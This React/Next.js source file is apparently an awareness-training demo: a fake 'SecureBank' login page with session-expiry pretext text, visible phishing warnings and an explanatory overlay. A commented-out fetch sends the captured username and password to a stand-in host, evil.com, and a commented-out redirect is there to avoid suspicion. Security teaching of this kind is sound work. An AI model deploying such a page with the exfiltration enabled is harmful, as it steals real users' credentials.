"use client";

import { useState } from "react";
import Link from "next/link";

export default function PhishingPage() {
  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [stolen, setStolen] = useState(false);

  const handleSubmit = (e: React.FormEvent) => {
    e.preventDefault();

    // Simulate stealing credentials
    console.log("🚨 CREDENTIALS STOLEN 🚨");
    console.log("Username:", username);
    console.log("Password:", password);

    // In real attack, would send to attacker's server:
    // fetch('http://evil.com/steal', {
    //   method: 'POST',
    //   body: JSON.stringify({ username, password })
    // })

    setStolen(true);

    // Then redirect to real site to avoid suspicion
    setTimeout(() => {
      // window.location.href = 'http://localhost:3000'
    }, 2000);
  };

  if (stolen) {
    return (
      <div className="min-h-screen bg-gradient-to-br from-blue-600 to-blue-800 flex items-center justify-center p-4">
        <div className="bg-white rounded-lg shadow-2xl p-8 max-w-md text-center">
          <div className="text-6xl mb-4">🎣</div>
          <h1 className="text-3xl font-bold text-red-600 mb-4">
            Credentials Captured!
          </h1>
          <div className="bg-red-50 border border-red-200 p-4 rounded mb-4">
            <p className="text-sm text-gray-700 mb-2">Stolen Data:</p>
            <div className="text-left bg-black text-green-400 p-3 rounded font-mono text-xs">
              <div>Username: {username}</div>
              <div>Password: {password}</div>
              <div className="mt-2 text-red-400">
                → Sent to attacker's server
              </div>
            </div>
          </div>
          <p className="text-gray-600 text-sm">
            In a real attack, you would now be redirected to the legitimate
            site, completely unaware your credentials were stolen.
          </p>
          <Link
            href="/"
            className="mt-4 inline-block bg-blue-600 text-white px-6 py-2 rounded hover:bg-blue-700"
          >
            Back to Attacker Home
          </Link>
        </div>
      </div>
    );
  }

  return (
    <div className="min-h-screen bg-gradient-to-br from-blue-600 to-blue-800 flex items-center justify-center p-4">
      {/* Fake Bank Login Page - Looks identical to real site */}
      <div className="bg-white rounded-lg shadow-2xl p-8 max-w-md w-full">
        <div className="text-center mb-8">
          {/* Fake logo */}
          <div className="text-4xl mb-2">🏦</div>
          <h1 className="text-3xl font-bold text-blue-900">SecureBank</h1>
          <p className="text-sm text-gray-600 mt-2">
            Your session has expired. Please sign in again.
          </p>
        </div>

        <div className="bg-yellow-50 border border-yellow-300 p-3 rounded mb-6 text-sm">
          <p className="text-yellow-800">
            ⚠️ For security purposes, we need to verify your identity.
          </p>
        </div>

        <form onSubmit={handleSubmit} className="space-y-4">
          <div>
            <label className="block text-sm font-medium text-gray-700 mb-2">
              Username or Email
            </label>
            <input
              type="text"
              value={username}
              onChange={(e) => setUsername(e.target.value)}
              className="w-full px-4 py-2 border border-gray-300 rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-transparent text-gray-900"
              placeholder="Enter your username"
              required
            />
          </div>

          <div>
            <label className="block text-sm font-medium text-gray-700 mb-2">
              Password
            </label>
            <input
              type="password"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              className="w-full px-4 py-2 border border-gray-300 rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-transparent text-gray-900"
              placeholder="Enter your password"
              required
            />
          </div>

          <div className="flex items-center">
            <input
              type="checkbox"
              id="remember"
              className="h-4 w-4 text-blue-600 focus:ring-blue-500 border-gray-300 rounded"
            />
            <label
              htmlFor="remember"
              className="ml-2 block text-sm text-gray-700"
            >
              Remember me
            </label>
          </div>

          <button
            type="submit"
            className="w-full bg-blue-600 hover:bg-blue-700 text-white font-bold py-3 px-4 rounded-lg transition-colors"
          >
            Sign In
          </button>
        </form>

        <div className="mt-6 text-center">
          <a href="#" className="text-sm text-blue-600 hover:underline">
            Forgot password?
          </a>
        </div>

        <div className="mt-8 pt-6 border-t border-gray-200">
          <div className="flex items-center justify-center space-x-2 text-xs text-gray-500">
            <span>🔒</span>
            <span>Secure Connection</span>
            <span className="text-green-600">SSL Encrypted</span>
          </div>
        </div>

        {/* Hidden indicators this is fake (for demo) */}
        <div className="mt-6 bg-red-900 text-white p-3 rounded text-xs">
          <p className="font-bold mb-1">⚠️ THIS IS A PHISHING DEMO PAGE</p>
          <p>Real phishing pages look EXACTLY like legitimate sites.</p>
          <p className="mt-2">
            Check the URL! Real site: bank.com | This site: localhost:3002
          </p>
        </div>
      </div>

      {/* Educational overlay */}
      <div className="fixed top-4 right-4 bg-black text-green-400 p-4 rounded border border-green-500 max-w-sm font-mono text-xs">
        <h3 className="font-bold mb-2">Phishing Attack Active:</h3>
        <ul className="space-y-1 list-disc list-inside">
          <li>Fake login page (looks real)</li>
          <li>Wrong URL (localhost:3002 vs bank.com)</li>
          <li>Credentials sent to attacker</li>
          <li>User redirected to real site</li>
          <li>User never knows they were compromised</li>
        </ul>
      </div>
    </div>
  );
}
